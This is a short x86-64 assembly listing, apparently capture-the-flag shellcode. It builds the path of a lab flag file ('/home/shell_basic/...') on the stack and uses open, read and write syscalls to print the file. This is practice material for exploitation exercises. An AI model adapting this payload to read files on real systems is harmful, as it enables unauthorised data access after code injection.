section .text
global _start
_start:
    sub rsp, 0x100 
    mov rax, 0x68732f656d6f682f
    mov [rsp], rax
    mov rax, 0x697361625f6c6c65
    mov [rsp+8], rax
    mov rax, 0x6e5f67616c662f63
    mov [rsp+16], rax
    mov rax, 0x6c5f73695f656d61
    mov [rsp+24], rax
    mov rax, 0x676e6f6f6f6f6f6f
    mov [rsp+32], rax
    mov byte [rsp+40], 0

    mov rdi, rsp 
    xor rsi, rsi 
    xor rdx, rdx 
    mov rax, 2   
    syscall

    mov rdi, rax
    mov rsi, rsp
    mov rdx, 0x1000
    xor rax, rax
    syscall

    mov rdx, rax
    mov rsi, rsp
    mov rdi, 1  
    mov rax, 1   
    syscall

    xor rdi, rdi
    mov rax, 60
    syscall